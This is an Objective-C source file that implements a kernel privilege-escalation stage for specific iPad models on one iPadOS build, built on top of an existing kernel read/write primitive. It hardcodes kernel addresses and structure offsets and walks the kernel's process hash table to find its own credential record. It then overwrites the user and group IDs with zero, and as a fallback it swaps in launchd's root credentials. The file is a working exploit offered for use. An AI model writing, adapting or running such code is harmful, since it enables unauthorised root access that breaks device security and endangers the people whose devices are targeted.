// iPad14,5 / iPad14,6 on iPadOS 27.0.1 (24A446) root escalation over Terminus KRW.
//
// Static addresses are pre-KASLR VAs from kernelcache.release.ipad14
// (sha256 9bb7bb12...d449e5a). Evidence for each offset is in
// work/ipad14_5_offsets_notes.md.
//
// Chain:
//   pid hash -> proc -> p_ro (+0x18) -> p_ucred (+0x30)
// The live ucred uid/gid fields are checked against getuid()/getgid() before
// any write. The whole sequence runs inside the acknowledged bulk session so a
// handful of 16-byte windows covers the work instead of dozens of ANE loads.

#import "ipad14_5_root.h"

#import <errno.h>
#import <stdarg.h>
#import <string.h>
#import <sys/sysctl.h>
#import <unistd.h>

static const uint64_t kIPad145StaticKernelBase = 0xfffffe000700c000ULL;
static const uint64_t kIPad145AllProc = 0xfffffe000b6bc540ULL;
static const uint64_t kIPad145SecondProcList = 0xfffffe000b6bc548ULL;
static const uint64_t kIPad145KernProcPtr = 0xfffffe0007e9b0b8ULL;
static const uint64_t kIPad145PidHashDescriptor = 0xfffffe000b6fb1f8ULL;

static const uint64_t kProcListNext = 0x0;
static const uint64_t kProcRo = 0x18;
static const uint64_t kProcPid = 0x60;
static const uint64_t kProcRoUcred = 0x30;

static const uint64_t kUcredQ18 = 0x18; // uid (low32) | ruid (high32)
static const uint64_t kUcredQ20 = 0x20; // svuid (low32) | ngroups (high32)
static const uint64_t kUcredQ28 = 0x28; // cr_groups[0] = gid (low32) | cr_groups[1] (high32)
static const uint64_t kUcredQ68 = 0x68; // rgid (low32) | svgid (high32)

static BOOL SysctlEquals(const char *name, const char *expected)
{
    char value[64] = {0};
    size_t size = sizeof(value);
    if (sysctlbyname(name, value, &size, NULL, 0) != 0 || size == 0) {
        return NO;
    }
    value[sizeof(value) - 1] = '\0';
    return strcmp(value, expected) == 0;
}

BOOL KRWIPad14RootProfileMatches(void)
{
    return (SysctlEquals("hw.machine", "iPad14,5") ||
            SysctlEquals("hw.machine", "iPad14,6")) &&
           SysctlEquals("kern.osversion", "24A446");
}

static BOOL IsKernelPointer(uint64_t value)
{
    if (value == 0) return NO;
    uint64_t normalized = value | 0x0f00000000000000ULL;
    return (normalized & 0xffff800000000000ULL) == 0xffff800000000000ULL;
}

static void Emit(krw_log_block_t logger, NSString *format, ...)
{
    if (!logger) return;
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    logger(line);
}

static BOOL Read64(uint64_t address, uint64_t *out, krw_log_block_t logger,
                   NSString *label)
{
    uint64_t value = 0;
    int status = krw_kreadbuf(address, &value, sizeof(value));
    if (status != KRWStatusOK) {
        Emit(logger, @"ROOT FAIL read %@ @%#llx: %@", label,
             (unsigned long long)address, krw_last_error() ?: @"?");
        return NO;
    }
    *out = value;
    Emit(logger, @"ROOT read %@ @%#llx = %#llx", label,
         (unsigned long long)address, (unsigned long long)value);
    return YES;
}

static BOOL Write64(uint64_t address, uint64_t value, krw_log_block_t logger,
                    NSString *label)
{
    int status = krw_kwritebuf(address, &value, sizeof(value));
    if (status != KRWStatusOK) {
        Emit(logger, @"ROOT FAIL write %@ @%#llx: %@", label,
             (unsigned long long)address, krw_last_error() ?: @"?");
        return NO;
    }
    uint64_t readback = 0;
    int readStatus = krw_kreadbuf(address, &readback, sizeof(readback));
    if (readStatus != KRWStatusOK || readback != value) {
        Emit(logger, @"ROOT FAIL verify %@ @%#llx: back=%#llx want=%#llx %@",
             label, (unsigned long long)address, (unsigned long long)readback,
             (unsigned long long)value, krw_last_error() ?: @"?");
        return NO;
    }
    Emit(logger, @"ROOT wrote %@ @%#llx = %#llx (verified)", label,
         (unsigned long long)address, (unsigned long long)value);
    return YES;
}

// proc_find's hash: pid ^= pid >> 16; *0x7feb352d; ^= >>15; *0x846ca68b; ^= >>16.
static uint32_t ProcPIDHash(uint32_t pid)
{
    uint32_t x = pid ^ (pid >> 16);
    x *= 0x7feb352dU;
    x ^= x >> 15;
    x *= 0x846ca68bU;
    return x ^ (x >> 16);
}

// Mirrors proc_find's bucket walk:
//   desc = *pid_hash_descriptor;
//   shift = (desc >> 48) & 0x3f; table = desc | 0xff000000000000;
//   bucket = hash & (-1ULL >> shift); entry = table[bucket];
//   link points at proc + 0xa0; pid is at link - 0x40; next is *link.
static BOOL FindProcByHash(uint64_t slide, pid_t wanted, uint64_t *out,
                           krw_log_block_t logger)
{
    uint64_t descAddr = kIPad145PidHashDescriptor + slide;
    uint64_t desc = 0;
    if (!Read64(descAddr, &desc, logger, @"pid_hash_descriptor")) {
        return NO;
    }
    uint32_t shift = (uint32_t)((desc >> 48) & 0x3f);
    uint64_t table = desc | 0xff000000000000ULL;
    uint64_t mask = 0xffffffffffffffffULL >> shift;
    uint32_t hash = ProcPIDHash((uint32_t)wanted);
    uint32_t bucket = hash & (uint32_t)mask;
    uint64_t slotAddr = table + ((uint64_t)bucket << 3);
    Emit(logger, @"ROOT hash desc=%#llx shift=%u table=%#llx mask=%#llx pid=%d hash=%#x bucket=%u slot=%#llx",
         (unsigned long long)desc, shift, (unsigned long long)table,
         (unsigned long long)mask, wanted, hash, bucket,
         (unsigned long long)slotAddr);

    uint64_t link = 0;
    if (krw_kreadbuf(slotAddr, &link, sizeof(link)) != KRWStatusOK) {
        Emit(logger, @"ROOT hash slot read failed @%#llx: %@",
             (unsigned long long)slotAddr, krw_last_error() ?: @"?");
        return NO;
    }
    for (int hop = 0; hop < 64 && link != 0; hop++) {
        if (!IsKernelPointer(link)) {
            Emit(logger, @"ROOT hash chain stopped at hop %d: link=%#llx not kernel",
                 hop, (unsigned long long)link);
            return NO;
        }
        uint32_t pid = 0;
        if (krw_kreadbuf(link - 0x40, &pid, sizeof(pid)) != KRWStatusOK) {
            Emit(logger, @"ROOT hash pid read failed at %#llx: %@",
                 (unsigned long long)(link - 0x40), krw_last_error() ?: @"?");
            return NO;
        }
        if (pid == (uint32_t)wanted) {
            uint64_t proc = link - 0xa0;
            Emit(logger, @"ROOT found pid %d at proc %#llx via pid hash (bucket %u, hop %d)",
                 wanted, (unsigned long long)proc, bucket, hop);
            if (out) *out = proc;
            return YES;
        }
        uint64_t next = 0;
        if (krw_kreadbuf(link, &next, sizeof(next)) != KRWStatusOK) {
            Emit(logger, @"ROOT hash next read failed at %#llx: %@",
                 (unsigned long long)link, krw_last_error() ?: @"?");
            return NO;
        }
        link = next;
    }
    Emit(logger, @"ROOT pid %d not found in pid hash bucket %u (slot=%#llx)",
         wanted, bucket, (unsigned long long)slotAddr);
    return NO;
}

// Bounded diagnostic walk. Reads only pid and next per entry.
static BOOL WalkProcList(uint64_t headAddr, NSString *name, pid_t wanted,
                         uint64_t *out, int maxEntries, krw_log_block_t logger)
{
    uint64_t proc = 0;
    if (krw_kreadbuf(headAddr, &proc, sizeof(proc)) != KRWStatusOK) {
        Emit(logger, @"ROOT %@ head read failed @%#llx: %@", name,
             (unsigned long long)headAddr, krw_last_error() ?: @"?");
        return NO;
    }
    Emit(logger, @"ROOT %@ head @%#llx = %#llx", name,
         (unsigned long long)headAddr, (unsigned long long)proc);
    for (int depth = 0; depth < maxEntries && proc != 0; depth++) {
        if (!IsKernelPointer(proc)) {
            Emit(logger, @"ROOT %@[%d] proc=%#llx not a kernel pointer", name, depth,
                 (unsigned long long)proc);
            break;
        }
        uint32_t pid = 0;
        uint64_t next = 0;
        if (krw_kreadbuf(proc + kProcPid, &pid, sizeof(pid)) != KRWStatusOK ||
            krw_kreadbuf(proc + kProcListNext, &next, sizeof(next)) != KRWStatusOK) {
            Emit(logger, @"ROOT %@[%d] read failed at proc=%#llx", name, depth,
                 (unsigned long long)proc);
            break;
        }
        Emit(logger, @"ROOT %@[%d] proc=%#llx pid=%u next=%#llx", name, depth,
             (unsigned long long)proc, pid, (unsigned long long)next);
        if (pid == (uint32_t)wanted) {
            if (out) *out = proc;
            return YES;
        }
        proc = next;
    }
    return NO;
}

static BOOL FindProc(uint64_t slide, pid_t wanted, uint64_t *out,
                     krw_log_block_t logger)
{
    if (FindProcByHash(slide, wanted, out, logger)) {
        return YES;
    }
    if (WalkProcList(kIPad145AllProc + slide, @"allproc", wanted, out, 8, logger) ||
        WalkProcList(kIPad145SecondProcList + slide, @"list+8", wanted, out, 8, logger)) {
        return YES;
    }
    uint64_t kernproc = 0;
    if (krw_kreadbuf(kIPad145KernProcPtr + slide, &kernproc, sizeof(kernproc)) == KRWStatusOK) {
        uint64_t pidword = 0;
        uint32_t kernpid = 0;
        if (IsKernelPointer(kernproc) &&
            krw_kreadbuf(kernproc + kProcPid, &pidword, sizeof(pidword)) == KRWStatusOK) {
            kernpid = (uint32_t)pidword;
        }
        Emit(logger, @"ROOT kernproc global @%#llx = %#llx (pid=%u)",
             (unsigned long long)(kIPad145KernProcPtr + slide),
             (unsigned long long)kernproc, kernpid);
    }
    Emit(logger, @"ROOT pid %d not found via pid hash or proc lists", wanted);
    return NO;
}

static int EscalateBody(uint64_t slide, krw_log_block_t logger)
{
    uid_t realUid = getuid();
    gid_t realGid = getgid();
    Emit(logger, @"ROOT before: uid=%u euid=%u gid=%u egid=%u",
         (unsigned)realUid, (unsigned)geteuid(), (unsigned)realGid,
         (unsigned)getegid());

    uint64_t selfProc = 0;
    if (!FindProc(slide, getpid(), &selfProc, logger)) {
        return KRWStatusVerificationFailed;
    }
    uint64_t selfRo = 0, selfCred = 0;
    if (!Read64(selfProc + kProcRo, &selfRo, logger, @"self.p_ro") ||
        !IsKernelPointer(selfRo) ||
        !Read64(selfRo + kProcRoUcred, &selfCred, logger, @"self.p_ucred") ||
        !IsKernelPointer(selfCred)) {
        Emit(logger, @"ROOT FAIL: self proc/ro/ucred chain invalid");
        return KRWStatusVerificationFailed;
    }

    uint64_t q18 = 0, q20 = 0, q28 = 0, q68 = 0;
    if (!Read64(selfCred + kUcredQ18, &q18, logger, @"cred.q18") ||
        !Read64(selfCred + kUcredQ20, &q20, logger, @"cred.q20") ||
        !Read64(selfCred + kUcredQ28, &q28, logger, @"cred.q28") ||
        !Read64(selfCred + kUcredQ68, &q68, logger, @"cred.q68")) {
        return KRWStatusVerificationFailed;
    }
    uint32_t uid = (uint32_t)q18;
    uint32_t ruid = (uint32_t)(q18 >> 32);
    uint32_t svuid = (uint32_t)q20;
    uint32_t ngroups = (uint32_t)(q20 >> 32);
    uint32_t gid = (uint32_t)q28;
    uint32_t rgid = (uint32_t)q68;
    uint32_t svgid = (uint32_t)(q68 >> 32);
    BOOL uidLayout = uid == (uint32_t)realUid && ruid == (uint32_t)realUid &&
                     svuid == (uint32_t)realUid;
    BOOL gidLayout = gid == (uint32_t)realGid;
    Emit(logger, @"ROOT cred fields: uid=%u ruid=%u svuid=%u ngroups=%u gid=%u rgid=%u svgid=%u",
         uid, ruid, svuid, ngroups, gid, rgid, svgid);
    Emit(logger, @"ROOT uid layout check: %@; gid layout check: %@",
         uidLayout ? @"MATCH" : @"MISMATCH", gidLayout ? @"MATCH" : @"MISMATCH");

    if (uidLayout) {
        (void)Write64(selfCred + kUcredQ18, 0, logger, @"cred.q18.zero");
        (void)Write64(selfCred + kUcredQ20, q20 & 0xffffffff00000000ULL,
                      logger, @"cred.q20.svuid=0");
        if (gidLayout) {
            (void)Write64(selfCred + kUcredQ28, q28 & 0xffffffff00000000ULL,
                          logger, @"cred.q28.gid=0");
            if (rgid == (uint32_t)realGid && svgid == (uint32_t)realGid) {
                (void)Write64(selfCred + kUcredQ68, 0, logger, @"cred.q68.rgid/svgid=0");
            }
        }
    }

    Emit(logger, @"ROOT after in-place patch: uid=%u euid=%u gid=%u egid=%u",
         (unsigned)getuid(), (unsigned)geteuid(), (unsigned)getgid(),
         (unsigned)getegid());
    if (geteuid() == 0 && getuid() == 0) {
        Emit(logger, @"KRW_API ROOT PASS uid=0 euid=0 gid=%u egid=%u (in-place ucred)",
             (unsigned)getgid(), (unsigned)getegid());
        return KRWStatusOK;
    }

    Emit(logger, @"ROOT in-place patch did not yield uid 0; trying launchd cred borrow");
    uint64_t launchdProc = 0;
    if (!FindProc(slide, 1, &launchdProc, logger)) {
        return KRWStatusVerificationFailed;
    }
    uint64_t launchdRo = 0, launchdCred = 0, launchdQ18 = 0;
    if (!Read64(launchdProc + kProcRo, &launchdRo, logger, @"launchd.p_ro") ||
        !IsKernelPointer(launchdRo) ||
        !Read64(launchdRo + kProcRoUcred, &launchdCred, logger, @"launchd.p_ucred") ||
        !IsKernelPointer(launchdCred) ||
        !Read64(launchdCred + kUcredQ18, &launchdQ18, logger, @"launchd.cred.q18")) {
        Emit(logger, @"ROOT FAIL: launchd proc/ro/ucred chain invalid");
        return KRWStatusVerificationFailed;
    }
    if ((uint32_t)launchdQ18 != 0) {
        Emit(logger, @"ROOT FAIL: launchd cred uid is %u, expected 0", (uint32_t)launchdQ18);
        return KRWStatusVerificationFailed;
    }
    if (!Write64(selfRo + kProcRoUcred, launchdCred, logger, @"self.p_ro.p_ucred")) {
        return KRWStatusVerificationFailed;
    }
    Emit(logger, @"ROOT after launchd borrow: uid=%u euid=%u gid=%u egid=%u",
         (unsigned)getuid(), (unsigned)geteuid(), (unsigned)getgid(),
         (unsigned)getegid());
    if (geteuid() == 0 && getuid() == 0) {
        Emit(logger, @"KRW_API ROOT PASS uid=0 euid=0 (launchd ucred borrow)");
        return KRWStatusOK;
    }
    Emit(logger, @"ROOT FAIL: euid is still %u", (unsigned)geteuid());
    return KRWStatusVerificationFailed;
}

int KRWIPad145EscalateToRoot(krw_log_block_t logger)
{
    if (!KRWIPad14RootProfileMatches()) {
        Emit(logger, @"ROOT skipped: profile is not iPad14,5/14,6 on 24A446");
        return KRWStatusInvalidArgument;
    }
    if (!krw_is_ready()) {
        Emit(logger, @"ROOT skipped: KRW is not ready");
        return KRWStatusNotReady;
    }

    KRWInfo info = krw_info();
    uint64_t slide = info.kernelSlide;
    if (info.kernelBase != kIPad145StaticKernelBase + slide) {
        Emit(logger, @"ROOT FAIL base mismatch: info=%#llx expected=%#llx (slide %#llx)",
             (unsigned long long)info.kernelBase,
             (unsigned long long)(kIPad145StaticKernelBase + slide),
             (unsigned long long)slide);
        return KRWStatusVerificationFailed;
    }
    Emit(logger, @"ROOT session base=%#llx slide=%#llx caps=%#llx",
         (unsigned long long)info.kernelBase,
         (unsigned long long)info.kernelSlide,
         (unsigned long long)info.capabilities);

    int bulkBegin = krw_kread_bulk_session_begin();
    BOOL bulkActive = bulkBegin == KRWStatusOK;
    if (bulkActive) {
        Emit(logger, @"ROOT bulk session open");
    } else {
        Emit(logger, @"ROOT bulk session unavailable: %@ (falling back to per-read clean path)",
             krw_last_error() ?: @"?");
    }

    int result = EscalateBody(slide, logger);

    if (bulkActive) {
        int bulkEnd = krw_kread_bulk_session_end();
        Emit(logger, @"ROOT bulk session end: %@",
             bulkEnd == KRWStatusOK ? @"OK" : (krw_last_error() ?: @"?"));
        if (bulkEnd != KRWStatusOK && result == KRWStatusOK) {
            result = KRWStatusVerificationFailed;
        }
    }
    return result;
}
